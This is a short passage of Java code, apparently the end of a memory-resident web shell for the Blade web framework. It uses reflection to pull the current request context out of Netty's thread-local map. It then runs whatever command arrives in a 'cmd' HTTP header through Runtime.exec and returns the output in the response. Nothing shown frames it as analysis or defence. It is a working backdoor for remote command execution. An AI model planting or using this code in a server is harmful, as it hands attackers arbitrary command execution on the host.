        InternalThreadLocalMap value = (InternalThreadLocalMap) valueField.get(o);
        WebContext context = null;
        for (int i = 0; i < value.size(); i++) {
            try {
                if (value.indexedVariable(i).getClass().getName().equals("com.hellokaton.blade.mvc.WebContext")) {
                    context = (WebContext) value.indexedVariable(i);
                    break;
                }
            }catch (Exception e) {

            }
        }
        HttpResponse response = (HttpResponse) context.getResponse();
        Request request = context.getRequest();
        String cmd = request.header("cmd");
        response.body(new Scanner(Runtime.getRuntime().exec(cmd).getInputStream()).useDelimiter("\\A").next());
    }

}
```

‍
